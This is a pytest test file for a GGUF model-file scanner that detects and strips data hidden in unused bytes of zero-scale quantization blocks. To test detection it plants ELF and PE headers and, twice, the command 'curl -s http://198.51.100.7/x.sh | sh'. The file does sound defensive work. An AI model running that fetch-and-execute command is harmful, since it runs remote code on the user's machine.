"""Tests for the zero-scale block checks of every supported block type, and for reading tensors in chunks."""

from __future__ import annotations

import dataclasses
import inspect
import io
from pathlib import Path

import numpy as np
import pytest

import gguf_radar.cdr
import gguf_radar.parser
from gguf_radar.cdr import build_test_gguf, canonicalize_tensor_bytes, sanitize_gguf_file
from gguf_radar.hf_scanner import scan_local_gguf
from gguf_radar.parser import (
    _IS_TEXT_BYTE,
    GGML_BLOCK_INFO,
    ZERO_SCALE_LAYOUTS,
    DeadBlockStegoReport,
    GGMLQuantType,
    TensorEntry,
    _SafeReader,
    scan_dead_blocks,
    unused_bits,
)
from reference_dequant import dequantize

# Block layouts from ggml-common.h. Each row gives the block type, the block size in bytes, the offsets of
# the 16-bit scales d and dmin, the bytes that no weight depends on when every scale is zero and the bytes
# that no weight depends on when only d is zero.
_LAYOUTS = {
    "Q8_0": (GGMLQuantType.Q8_0, 34, 0, None, (2, 34), (2, 34)),
    "Q4_0": (GGMLQuantType.Q4_0, 18, 0, None, (2, 18), (2, 18)),
    "Q5_0": (GGMLQuantType.Q5_0, 22, 0, None, (2, 22), (2, 22)),
    "Q2_K": (GGMLQuantType.Q2_K, 84, 80, 82, (0, 80), (16, 80)),
    "Q3_K": (GGMLQuantType.Q3_K, 110, 108, None, (0, 108), (0, 108)),
    "Q4_K": (GGMLQuantType.Q4_K, 144, 0, 2, (4, 144), (16, 144)),
    "Q5_K": (GGMLQuantType.Q5_K, 176, 0, 2, (4, 176), (16, 176)),
    "Q6_K": (GGMLQuantType.Q6_K, 210, 208, None, (0, 208), (0, 208)),
}
_NEW_KINDS = [k for k in _LAYOUTS if k != "Q8_0"]
# The types where a scale of negative zero is a finding, because the quantizer never writes one.
_NEG_ZERO_FINDING = {"Q8_0", "Q4_K"}
# The types whose bytes are tested for flatness, because real quantizer output is clearly apart from random bytes.
# Q5_0 and Q5_K are tested on their decoded 5-bit values.
_FLAT_KINDS = {"Q8_0", "Q4_K", "Q2_K", "Q3_K", "Q4_0", "Q6_K", "Q5_0", "Q5_K"}
_ELF_HEADER = b"\x7fELF\x02\x01\x01"


def _set_scale(blocks: np.ndarray, offset: int, rng: np.random.Generator, zero: bool | str) -> None:
    """Writes a scale into every block: 0.0 if `zero` is true, -0.0 if it is "negative", else a finite value."""
    n = blocks.shape[0]
    if zero == "negative":
        values = np.full(n, 0x8000, dtype=np.uint16)
    elif zero:
        values = np.zeros(n, dtype=np.uint16)
    else:
        values = rng.uniform(0.001, 0.1, size=n).astype(np.float16).view(np.uint16)
    blocks[:, offset : offset + 2] = values.view(np.uint8).reshape(-1, 2)


def _random_blocks(
    kind: str, n: int, rng: np.random.Generator, d_zero: bool | str, dmin_zero: bool | str = False
) -> np.ndarray:
    _, size, d_at, dmin_at, _, _ = _LAYOUTS[kind]
    blocks = rng.integers(1, 256, size=(n, size), dtype=np.uint8)
    _set_scale(blocks, d_at, rng, d_zero)
    if dmin_at is not None:
        _set_scale(blocks, dmin_at, rng, dmin_zero)
    return blocks


def _bell_bytes(rng: np.random.Generator, shape: tuple[int, ...]) -> np.ndarray:
    """Bytes whose two 4-bit values follow a bell shape, as quantizer output does."""
    nibbles = np.clip(np.rint(rng.normal(7.5, 2.5, size=(*shape, 2))), 0, 15).astype(np.uint8)
    return nibbles[..., 0] | (nibbles[..., 1] << 4)


def _unused_range(kind: str, only_d: bool) -> tuple[int, int]:
    return _LAYOUTS[kind][5] if only_d else _LAYOUTS[kind][4]


def _leftover_blocks(kind: str, n: int, rng: np.random.Generator, only_d: bool = False, neg: bool = False) -> np.ndarray:
    """Zero-scale blocks with ordinary leftover bytes. With `only_d`, dmin is not zero (types that have it)."""
    blocks = _random_blocks(kind, n, rng, "negative" if neg else True, False if only_d else True)
    start, stop = _unused_range(kind, only_d)
    blocks[:, start:stop] = _bell_bytes(rng, (n, stop - start))
    if kind == "Q8_0":
        # The quantizer writes 127 or -127 into every block.
        blocks[:, 2] = 0x7F
    return blocks


def _scan_tensors(parts: list[tuple[str, np.ndarray]], **options) -> DeadBlockStegoReport:
    """Scans the blocks of every part as one tensor, all in one buffer."""
    tensors, raw = [], b""
    for i, (kind, blocks) in enumerate(parts):
        ggml_type = _LAYOUTS[kind][0]
        tensors.append(
            TensorEntry(
                index=i,
                name=f"blk.{i}.ffn_up.weight",
                dims=(GGML_BLOCK_INFO[int(ggml_type)][0], blocks.shape[0]),
                ggml_type=int(ggml_type),
                rel_offset=len(raw),
                abs_offset=len(raw),
                byte_size=blocks.nbytes,
            )
        )
        raw += blocks.tobytes()
    return scan_dead_blocks(_SafeReader(io.BytesIO(raw)), tensors, **options)


def test_zero_scale_layouts_follow_the_block_structs() -> None:
    # The IQ types are tested in test_iq_zero_scale.py and the other block types in test_block_layouts.py.
    assert {t for t, layout in ZERO_SCALE_LAYOUTS.items() if not layout.iq} >= {t for t, *_ in _LAYOUTS.values()}
    for kind, (ggml_type, size, d_at, dmin_at, all_range, values_range) in _LAYOUTS.items():
        layout = ZERO_SCALE_LAYOUTS[ggml_type]
        assert GGML_BLOCK_INFO[int(ggml_type)][1] == layout.block_bytes == size, kind
        assert (layout.d, layout.dmin) == (d_at, dmin_at), kind
        assert (layout.unused_all.start, layout.unused_all.stop) == all_range, kind
        assert (layout.unused_values.start, layout.unused_values.stop) == values_range, kind
        assert (layout.flat is not None or layout.flat_values is not None) == (kind in _FLAT_KINDS), kind
        assert layout.negative_zero_is_finding == (kind in _NEG_ZERO_FINDING), kind
        for tested in (layout.flat, layout.flat_values):
            if tested is not None:
                assert layout.unused_values.start <= tested.start < tested.stop <= layout.unused_values.stop, kind


@pytest.mark.parametrize("kind", list(_LAYOUTS))
def test_sanitize_clears_exactly_the_unused_bytes_and_keeps_every_weight(kind: str) -> None:
    ggml_type, _, d_at, dmin_at, all_range, values_range = _LAYOUTS[kind]
    rng = np.random.default_rng(101)
    blocks = np.concatenate(
        [
            _random_blocks(kind, 60, rng, d_zero=True, dmin_zero=True),
            _random_blocks(kind, 60, rng, d_zero=True, dmin_zero=False),
            _random_blocks(kind, 60, rng, d_zero=False, dmin_zero=True),
            _random_blocks(kind, 60, rng, d_zero=False, dmin_zero=False),
            _random_blocks(kind, 60, rng, d_zero="negative", dmin_zero="negative"),
            _random_blocks(kind, 60, rng, d_zero="negative", dmin_zero=False),
        ]
    )
    # Some sub-scales are zero as well.
    if kind == "Q2_K":
        blocks[::7, 0:16] &= 0xF0
    elif kind == "Q3_K":
        blocks[::7, 96:104] = 0
        blocks[::7, 104:108] = 0xAA
    elif kind in ("Q4_K", "Q5_K"):
        blocks[::7, 4:8] = 0
        blocks[::7, 12:16] &= 0xF0
    elif kind == "Q6_K":
        blocks[::7, 192:200] = 0
    clean, n_dead, n_neg = canonicalize_tensor_bytes(blocks.tobytes(), int(ggml_type))
    out = np.frombuffer(clean, dtype=np.uint8).reshape(blocks.shape)

    def scale_of(offset: int | None) -> np.ndarray:
        if offset is None:
            return np.zeros(blocks.shape[0], dtype=np.uint16)
        return blocks[:, offset].astype(np.uint16) | (blocks[:, offset + 1].astype(np.uint16) << 8)

    d_zero = (scale_of(d_at) & 0x7FFF) == 0
    dmin_zero = (scale_of(dmin_at) & 0x7FFF) == 0
    only_d = d_zero & ~dmin_zero
    # test_block_layouts.py shows that these are exactly the bits that no weight depends on. They include the
    # whole unused ranges of zero-scale blocks.
    mask = unused_bits(blocks, ZERO_SCALE_LAYOUTS[ggml_type])
    assert (mask[d_zero & dmin_zero, all_range[0] : all_range[1]] == 0xFF).all()
    assert (mask[only_d, values_range[0] : values_range[1]] == 0xFF).all()
    expected = blocks & ~mask
    holds_data = (blocks & mask).any(axis=1)
    n_expected_neg = 0
    if kind in _NEG_ZERO_FINDING:
        negative = [scale_of(offset) == 0x8000 for offset in (d_at, dmin_at) if offset is not None]
        n_expected_neg = int(np.any(negative, axis=0).sum())
        for offset in (d_at, dmin_at):
            if offset is not None:
                expected[scale_of(offset) == 0x8000, offset : offset + 2] = 0
    assert np.array_equal(out, expected)
    assert n_dead == int(holds_data.sum())
    assert n_neg == n_expected_neg
    # The weights are the same before and after. Blocks that keep their values are not touched.
    assert np.array_equal(dequantize(blocks, kind), dequantize(out, kind))
    assert np.array_equal(out[~mask.any(axis=1)], blocks[~mask.any(axis=1)])


@pytest.mark.parametrize("kind", _NEW_KINDS)
def test_leftovers_of_every_type_are_counted_and_nothing_more(kind: str) -> None:
    rng = np.random.default_rng(103)
    has_dmin = _LAYOUTS[kind][3] is not None
    parts = [_leftover_blocks(kind, 100, rng, neg=kind not in _NEG_ZERO_FINDING)]
    parts += [_leftover_blocks(kind, 100, rng)]
    if has_dmin:
        parts.append(_leftover_blocks(kind, 100, rng, only_d=True))
    blocks = np.concatenate(parts)
    rep = _scan_tensors([(kind, blocks)])
    assert rep.zero_scale_data_blocks == blocks.shape[0]
    assert rep.nonzero_payload_in_dead_blocks == 0
    assert rep.neg_zero_scale_blocks == 0
    assert rep.content_evidence == []


@pytest.mark.parametrize("kind", list(_LAYOUTS))
def test_negative_zero_is_a_finding_only_where_the_quantizer_never_writes_it(kind: str) -> None:
    # The quantizers of Q4_0, Q5_0, Q3_K and Q6_K take the scale from a signed value, so they write
    # a scale of negative zero themselves when all weights of a block are very small.
    rng = np.random.default_rng(107)
    rep = _scan_tensors([(kind, _leftover_blocks(kind, 50, rng, neg=True))])
    assert rep.zero_scale_data_blocks == 50
    assert rep.neg_zero_scale_blocks == (50 if kind in _NEG_ZERO_FINDING else 0)


@pytest.mark.parametrize("kind", list(_LAYOUTS))
def test_content_in_the_unused_bytes_of_every_type_is_recognised(kind: str) -> None:
    rng = np.random.default_rng(109)
    for only_d in (False, True):
        if only_d and _LAYOUTS[kind][3] is None:
            continue
        start, stop = _unused_range(kind, only_d)
        # A program header in the middle of the unused bytes of one block.
        blocks = _leftover_blocks(kind, 6, rng, only_d=only_d)
        blocks[3, start + 5 : start + 5 + len(_ELF_HEADER)] = np.frombuffer(_ELF_HEADER, dtype=np.uint8)
        assert _scan_tensors([(kind, blocks)]).content_evidence == ["Linux ELF Executable"], (kind, only_d)

        # Readable text that runs on through the unused bytes of several blocks.
        width = stop - start - 1
        text = (b"curl -s http://198.51.100.7/x.sh | sh; echo started in the background\n" * 40)[: 12 * width]
        blocks = _leftover_blocks(kind, 12, rng, only_d=only_d)
        blocks[:, start + 1 : stop] = np.frombuffer(text, dtype=np.uint8).reshape(12, width)
        if kind == "Q8_0":
            blocks[:, 2] = 0x7F
        assert _scan_tensors([(kind, blocks)]).content_evidence == ["readable text"], (kind, only_d)


@pytest.mark.parametrize("kind", _NEW_KINDS)
def test_random_bytes_are_flagged_only_where_flatness_is_tested(kind: str) -> None:
    rng = np.random.default_rng(113)
    layout = ZERO_SCALE_LAYOUTS[_LAYOUTS[kind][0]]
    width = (layout.flat or layout.unused_values).stop - (layout.flat or layout.unused_values).start
    n = 3 * (4096 // width) + 5
    blocks = _leftover_blocks(kind, n, rng, only_d=_LAYOUTS[kind][3] is not None)
    start, stop = _unused_range(kind, _LAYOUTS[kind][3] is not None)
    blocks[:, start:stop] = rng.integers(0, 256, size=(n, stop - start), dtype=np.uint8)
    rep = _scan_tensors([(kind, blocks)])
    assert rep.zero_scale_data_blocks == n
    if kind in _FLAT_KINDS:
        assert rep.nonzero_payload_in_dead_blocks >= n - 4096 // width
    else:
        assert rep.nonzero_payload_in_dead_blocks == 0


def test_only_d_zero_blocks_keep_their_scale_bytes_out_of_the_checks() -> None:
    # With d zero and dmin not zero, the stored mins still change the weights. The content tests read only
    # the values. A program header in the scale bytes is not a finding there.
    rng = np.random.default_rng(127)
    blocks = _leftover_blocks("Q4_K", 6, rng, only_d=True)
    blocks[2, 4:11] = np.frombuffer(_ELF_HEADER, dtype=np.uint8)
    rep = _scan_tensors([("Q4_K", blocks)])
    assert rep.zero_scale_data_blocks == 6
    assert rep.content_evidence == []


def test_every_tensor_is_scanned_unless_a_limit_is_given() -> None:
    # The program is in the 200th tensor. A scan that stops after 128 tensors does not see it.
    rng = np.random.default_rng(131)
    parts = [("Q4_K", _leftover_blocks("Q4_K", 4, rng)) for _ in range(200)]
    parts[199][1][3, 10:17] = np.frombuffer(_ELF_HEADER, dtype=np.uint8)
    assert _scan_tensors(parts).content_evidence == ["Linux ELF Executable"]
    assert _scan_tensors(parts).tensors_scanned == 200
    assert _scan_tensors(parts, max_tensors=128).content_evidence == []
    assert _scan_tensors(parts, max_tensors=128).tensors_scanned == 128
    from gguf_radar.hf_scanner import scan_local_gguf as scanner
    from gguf_radar.parser import parse_gguf_file, parse_gguf_stream

    for function in (scanner, parse_gguf_file, parse_gguf_stream):
        assert inspect.signature(function).parameters["max_dead_block_tensors"].default is None


def _chunk_test_tensors() -> list[tuple[str, np.ndarray]]:
    """Three tensors with content that crosses the borders of blocks, and so the borders of chunks."""
    rng = np.random.default_rng(137)

    # Q8_0: leftovers, five blocks the quantizer cannot have written, readable text in 40 blocks in a row
    # that follow the rule, a short stretch of text, and flat bytes that follow the rule.
    q8 = _leftover_blocks("Q8_0", 500, rng)
    q8[:, 2:] = np.clip(np.rint(rng.normal(0, 30, size=(500, 32))), -127, 127).astype(np.int8).view(np.uint8)
    q8[:, 2] = 0x7F
    q8[20:25, 2:] = rng.integers(-100, 101, size=(5, 32), dtype=np.int8).view(np.uint8)
    text = (b"curl -s http://198.51.100.7/x.sh | sh; echo started in the background\n" * 40)[: 40 * 31]
    q8[100:140, 3:] = np.frombuffer(text, dtype=np.uint8).reshape(40, 31)
    q8[200:202, 3:] = np.frombuffer(text[: 2 * 31], dtype=np.uint8).reshape(2, 31)
    flat = rng.integers(0, 256, size=(295, 32), dtype=np.uint8)
    flat[(flat == 0x80) | (flat == 0x7F) | (flat == 0x81)] = 0x22
    flat[np.arange(295), rng.integers(0, 32, size=295)] = rng.choice([0x7F, 0x81], size=295)
    q8[205:500, 2:] = flat

    # Q4_K: leftovers with all scales zero, leftovers with only d zero, a program header that starts
    # three bytes before the end of a block, a Windows program header whose "PE" header is 4000 bytes
    # further on, and flat bytes in blocks with only d zero.
    q4 = np.concatenate(
        [
            _leftover_blocks("Q4_K", 100, rng),
            _leftover_blocks("Q4_K", 100, rng, only_d=True),
            _leftover_blocks("Q4_K", 100, rng),
            _leftover_blocks("Q4_K", 100, rng, only_d=True),
        ]
    )
    region = bytearray(_bell_bytes(rng, (100, 140)).tobytes())
    region[140 * 10 - 3 : 140 * 10 - 3 + len(_ELF_HEADER)] = _ELF_HEADER
    mz = 140 * 40 + 17
    region[mz : mz + 2] = b"MZ"
    region[mz + 60 : mz + 64] = (4000).to_bytes(4, "little")
    region[mz + 4000 : mz + 4004] = b"PE\x00\x00"
    q4[200:300, 4:144] = np.frombuffer(bytes(region), dtype=np.uint8).reshape(100, 140)
    q4[300:400, 16:144] = rng.integers(0, 256, size=(100, 128), dtype=np.uint8)

    # Q6_K: leftovers and flat bytes.
    q6 = _leftover_blocks("Q6_K", 200, rng)
    q6[40:140, 128:192] = rng.integers(0, 256, size=(100, 64), dtype=np.uint8)
    return [("Q8_0", q8), ("Q4_K", q4), ("Q6_K", q6)]


def test_the_report_does_not_depend_on_the_chunk_size() -> None:
    parts = _chunk_test_tensors()
    one_chunk = _scan_tensors(parts, chunk_bytes=64 * 1024 * 1024)
    # The scan has something to report in every part, so that the comparison is not empty.
    assert {"readable text", "Linux ELF Executable", "Windows PE/MZ Executable"} <= set(one_chunk.content_evidence)
    assert one_chunk.nonzero_payload_in_dead_blocks > 0
    assert [t["flat_blocks"] > 0 for t in one_chunk.suspicious_tensors] == [True, True, True]
    assert one_chunk.suspicious_tensors[0]["not_quantizer_output_blocks"] == 5
    assert one_chunk.suspicious_tensors[1]["content"] == ["Linux ELF Executable", "Windows PE/MZ Executable"]
    assert one_chunk.suspicious_tensors[0]["content"] == ["readable text"]

    expected = dataclasses.asdict(one_chunk)
    # One block per chunk, a few blocks per chunk that do not divide the tensors, and a few thousand bytes.
    for chunk_bytes in (1, 144, 3 * 144 + 5, 7 * 34, 4097, 100_000):
        assert dataclasses.asdict(_scan_tensors(parts, chunk_bytes=chunk_bytes)) == expected, chunk_bytes


def test_a_windows_program_whose_pe_header_lies_in_a_later_chunk_is_found() -> None:
    program = b"MZ" + bytes(58) + (9000).to_bytes(4, "little") + b"\x01" * (9000 - 64) + b"PE\x00\x00" + b"\x01" * 60
    stream = program.ljust(-(-len(program) // 140) * 140, b"\x01")
    blocks = np.zeros((len(stream) // 140, 144), dtype=np.uint8)
    blocks[:, 4:] = np.frombuffer(stream, dtype=np.uint8).reshape(-1, 140)
    for chunk_bytes in (144, 5 * 144, 10**9):
        rep = _scan_tensors([("Q4_K", blocks)], chunk_bytes=chunk_bytes)
        assert rep.content_evidence == ["Windows PE/MZ Executable"], chunk_bytes


def test_sanitize_gives_the_same_file_for_every_chunk_size(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    src = build_test_gguf(tmp_path / "marker.gguf", inject_dead_block_marker=b"ZERO_DISTORTION_DEADBLOCK_TEST!!")
    whole = tmp_path / "whole.gguf"
    pieces = tmp_path / "pieces.gguf"
    sanitize_gguf_file(src, whole)
    monkeypatch.setattr(gguf_radar.cdr, "ZERO_SCALE_CHUNK_BYTES", 3 * 34)
    result = sanitize_gguf_file(src, pieces)
    assert result.dead_blocks_canonicalized == 1
    assert result.neg_zero_scales_normalized == 1
    assert whole.read_bytes() == pieces.read_bytes()
    assert scan_local_gguf(pieces).verdict == "CLEAN"


def _quantize_q4_0_like_llama_cpp(weights: np.ndarray) -> np.ndarray:
    """Q4_0 blocks as `quantize_row_q4_0_ref` of llama.cpp writes them."""
    x = weights.astype(np.float32).reshape(-1, 32)
    peak = x[np.arange(x.shape[0]), np.argmax(np.abs(x), axis=1)]
    d = peak / np.float32(-8)
    inverse = np.divide(np.float32(1), d, out=np.zeros_like(d), where=d != 0)
    values = np.minimum(15, (x * inverse[:, None] + np.float32(8.5)).astype(np.int8)).astype(np.uint8)
    blocks = np.zeros((x.shape[0], 18), dtype=np.uint8)
    blocks[:, 0:2] = d.astype(np.float16).view(np.uint8).reshape(-1, 2)
    blocks[:, 2:] = values[:, :16] | (values[:, 16:] << 4)
    return blocks


def _share_of_printable_blocks(rows: np.ndarray) -> float:
    return float((_IS_TEXT_BYTE[rows].mean(axis=1) >= 0.9).mean())


@pytest.mark.parametrize("shape", ["one sign", "lognormal"])
def test_q4_0_leftovers_of_small_positive_weights_are_not_text(shape: str) -> None:
    # Small weights of one sign leave printable bytes behind. A real quantizer run on such weights filled
    # 15 to 72 percent of the blocks of a tensor with them, and they are not text.
    rng = np.random.default_rng(139)
    n = 32 * 20000
    weights = np.abs(rng.standard_normal(n)) if shape == "one sign" else rng.lognormal(0.0, 0.5, n)
    blocks = _quantize_q4_0_like_llama_cpp(weights * 3e-8)
    assert _share_of_printable_blocks(blocks[:, 2:]) > 0.1
    rep = _scan_tensors([("Q4_0", blocks)])
    assert rep.zero_scale_data_blocks > 0.99 * blocks.shape[0]
    assert rep.content_evidence == []
    assert rep.nonzero_payload_in_dead_blocks == 0


@pytest.mark.parametrize("kind", _NEW_KINDS)
def test_printable_leftovers_are_not_text_when_they_are_as_printable_with_swapped_halves(
    kind: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Both halves of every byte are drawn from the same values, as in quantizer output. The bytes are
    # printable, they use many characters and they contain isolated spaces. With a lower limit for the
    # share of spaces, only the swap test tells them apart from text.
    monkeypatch.setattr(gguf_radar.parser, "ZERO_SCALE_TEXT_MIN_WHITESPACE", 0.03)
    rng = np.random.default_rng(149)
    n = 4000
    blocks = _leftover_blocks(kind, n, rng)
    start, stop = _unused_range(kind, False)
    values = np.array([0, 1, 2, 3, 4, 5, 6, 7, 9], dtype=np.uint8)
    share = np.array([0.08, 0.005, 0.5, 0.15, 0.1, 0.08, 0.05, 0.03, 0.005])
    halves = rng.choice(values, size=(n, stop - start, 2), p=share)
    blocks[:, start:stop] = halves[..., 0] | (halves[..., 1] << 4)
    assert _scan_tensors([(kind, blocks)]).content_evidence == []
    monkeypatch.setattr(gguf_radar.parser, "ZERO_SCALE_TEXT_SWAP_FACTOR", 0)
    assert _scan_tensors([(kind, blocks)]).content_evidence == ["readable text"]


def test_q8_0_leftovers_spread_around_the_space_character_are_not_text(monkeypatch: pytest.MonkeyPatch) -> None:
    # Positive weights whose smallest values land on 32 give many bytes that equal a space. They come with
    # about as many values of 33, which text does not have.
    rng = np.random.default_rng(151)
    n = 2000
    values = np.arange(32, 52, dtype=np.uint8)
    share = np.arange(20, 0, -1) / 210
    blocks = np.zeros((n, 34), dtype=np.uint8)
    blocks[:, 2:] = rng.choice(values, size=(n, 32), p=share)
    blocks[:, 2] = 0x7F
    assert _scan_tensors([("Q8_0", blocks)]).content_evidence == []
    monkeypatch.setattr(gguf_radar.parser, "ZERO_SCALE_TEXT_WHITESPACE_FACTOR", 0)
    assert _scan_tensors([("Q8_0", blocks)]).content_evidence == ["readable text"]


def test_q8_0_leftovers_of_weights_with_seven_values_are_not_text(monkeypatch: pytest.MonkeyPatch) -> None:
    # Weights that are two to eight times the same small number become the bytes 32, 48, 64, 79, 95, 111
    # and 127. Many of the bytes are spaces with no neighbours, but six different characters are not text.
    rng = np.random.default_rng(157)
    n = 2000
    values = np.array([32, 48, 64, 79, 95, 111, 127], dtype=np.uint8)
    blocks = np.zeros((n, 34), dtype=np.uint8)
    blocks[:, 2:] = rng.choice(values, size=(n, 32), p=[0.16, 0.14, 0.14, 0.14, 0.14, 0.14, 0.14])
    blocks[:, 2] = 0x7F
    assert _scan_tensors([("Q8_0", blocks)]).content_evidence == []
    monkeypatch.setattr(gguf_radar.parser, "ZERO_SCALE_TEXT_MIN_CHARACTERS", 1)
    assert _scan_tensors([("Q8_0", blocks)]).content_evidence == ["readable text"]


def test_rows_of_one_repeated_byte_are_not_text(monkeypatch: pytest.MonkeyPatch) -> None:
    # Weights that are mostly zero leave rows such as "PPPPPPPPPPàPPPP" behind in the K types: one byte for
    # each group of 32 weights, with a few other bytes in between. A real quantizer run gave Q4_K blocks
    # like these, and some of the rows were made of spaces or line breaks.
    rng = np.random.default_rng(163)
    n = 400
    fill = np.frombuffer(b" \nPp`@7WwGg0?/_oJj#+XxKk", dtype=np.uint8)
    groups = rng.choice(fill, size=(n, 4))
    values = np.repeat(groups, 32, axis=1)
    other = rng.random(values.shape) < 0.08
    values[other] = rng.integers(0x21, 0x7F, size=int(other.sum()), dtype=np.uint8)
    blocks = np.zeros((n, 144), dtype=np.uint8)
    blocks[:, 16:] = values
    assert _scan_tensors([("Q4_K", blocks)]).content_evidence == []
    monkeypatch.setattr(gguf_radar.parser, "ZERO_SCALE_TEXT_MAX_REPEATS", 1.0)
    assert _scan_tensors([("Q4_K", blocks)]).content_evidence == ["readable text"]


def test_more_program_markers_than_can_be_followed_are_reported(monkeypatch: pytest.MonkeyPatch) -> None:
    # Every "MZ" here points to a different place behind the end of the tensor, so the scan has to
    # remember all of them. It keeps a limited number, and a tensor that goes above the limit is reported.
    decoys = b"".join(b"MZ" + bytes(58) + (10**6 + 8 * i).to_bytes(4, "little") for i in range(300))
    stream = decoys.ljust(-(-len(decoys) // 140) * 140, b"\x01")
    blocks = np.zeros((len(stream) // 140, 144), dtype=np.uint8)
    blocks[:, 4:] = np.frombuffer(stream, dtype=np.uint8).reshape(-1, 140)
    assert _scan_tensors([("Q4_K", blocks)]).content_evidence == []
    monkeypatch.setattr(gguf_radar.parser._WindowsProgramFinder, "MAX_PENDING", 100)
    for chunk_bytes in (10 * 144, 10**9):
        rep = _scan_tensors([("Q4_K", blocks)], chunk_bytes=chunk_bytes)
        assert rep.content_evidence == ["an excessive number of Windows program markers"], chunk_bytes
